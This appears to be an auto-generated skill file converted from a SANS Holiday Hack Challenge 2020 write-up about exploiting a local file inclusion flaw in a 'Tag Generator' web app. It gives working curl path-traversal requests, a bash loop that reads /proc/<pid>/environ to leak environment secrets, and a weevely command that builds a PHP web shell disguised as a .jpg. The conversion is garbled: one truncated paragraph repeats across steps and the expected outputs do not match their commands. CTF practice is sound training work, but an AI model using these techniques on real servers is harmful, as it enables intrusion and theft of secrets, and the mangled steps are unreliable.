---
id: challenge-objective-8-broken-tag-generator-ef8131
name: Objective 8 – Broken Tag Generator
description: Help Noel Boetie fix the Tag Generator in the Wrapping Room. What value is in the environment variable GREETZ? Talk to Holly Evergreen in the kitchen for help with this.
category: web
triggers: [objective 8 broken tag generator, lfi, sans holiday hack challenge 2020, objective, broken, tag, generator]
tools: [curl, file]
artifacts: [.jpg, .txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: beta-j-sans-holiday-hack-challenge-2020-b6a2371579ce
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Objective 8 – Broken Tag Generator

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `beta-j-sans-holiday-hack-challenge-2020-b6a2371579ce.json` (`TECH-02781CB7038A306E`)
**Source validation:** `imported`

## When to use

- Objective 8 – Broken Tag Generator
- lfi
- SANS Holiday Hack Challenge 2020

## Steps

### 1. PROCEDURE:

Holly Evergreen and Noel Boetie both seem to think the problem is related to the file upload feature of the tag generator – so let’s start by looking at that. If we upload an image and look at the network events in the Firefox console, we see that the image file is renamed and is stored at a URI that looks similar to https://tag-generator.kringlecastle.com/image?id=f3870e1f-7f10-49c1-a84f-1a11c7ed71b1.jpg This looks like it might be vulnerable to LFI? Sure enough – it is! I try # curl https://ta

```bash
curl https://tag-generator.kringlecastle.com/image?id=../../../../../../../../app/lib/app.rb
```

**Expected:** Error in /app/lib/app.rb: Unsupported file type: /tmp/RackMultipart20201231-1-1m1x12e.php

### 2. PROCEDURE: (command 2)

Holly Evergreen and Noel Boetie both seem to think the problem is related to the file upload feature of the tag generator – so let’s start by looking at that. If we upload an image and look at the network events in the Firefox console, we see that the image file is renamed and is stored at a URI that looks similar to https://tag-generator.kringlecastle.com/image?id=f3870e1f-7f10-49c1-a84f-1a11c7ed71b1.jpg This looks like it might be vulnerable to LFI? Sure enough – it is! I try # curl https://ta

```bash
#!/bin/bash
for ((i=0; i<=32768; i++))
do
  echo $i
  curl https://tag-generator.kringlecastle.com/image?id=../../../../proc/$i/environ
done
```

**Expected:** Error in /app/lib/app.rb: Unsupported file type: /tmp/RackMultipart20201231-1-1m1x12e.php

### 3. PROCEDURE: (command 3)

Holly Evergreen and Noel Boetie both seem to think the problem is related to the file upload feature of the tag generator – so let’s start by looking at that. If we upload an image and look at the network events in the Firefox console, we see that the image file is renamed and is stored at a URI that looks similar to https://tag-generator.kringlecastle.com/image?id=f3870e1f-7f10-49c1-a84f-1a11c7ed71b1.jpg This looks like it might be vulnerable to LFI? Sure enough – it is! I try # curl https://ta

```bash
./tagscript.sh >> tagoutput.txt
```

**Expected:** Error in /app/lib/app.rb: Unsupported file type: /tmp/RackMultipart20201231-1-1m1x12e.php

### 4. Note

I have a hunch that this webapp can also be compromised by remote code execution (RCE). So I create a payload in weevely ending with a .jpg extension: Now I should be able to find uploadmeplease.jpg in the /tmp/ directory. And sure enough, running curl https://tag-generator.kringlecastle.com/image?id=../tmp/uploadmeplease.jpg shows me the php script – muahahaha. Although I thought it would be plain sailing from here on out, unfortunately I got stuck – although curl requests show me the contents

**Expected:** $ weevely generate pwnage /root/uploadmeplease.jpg

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
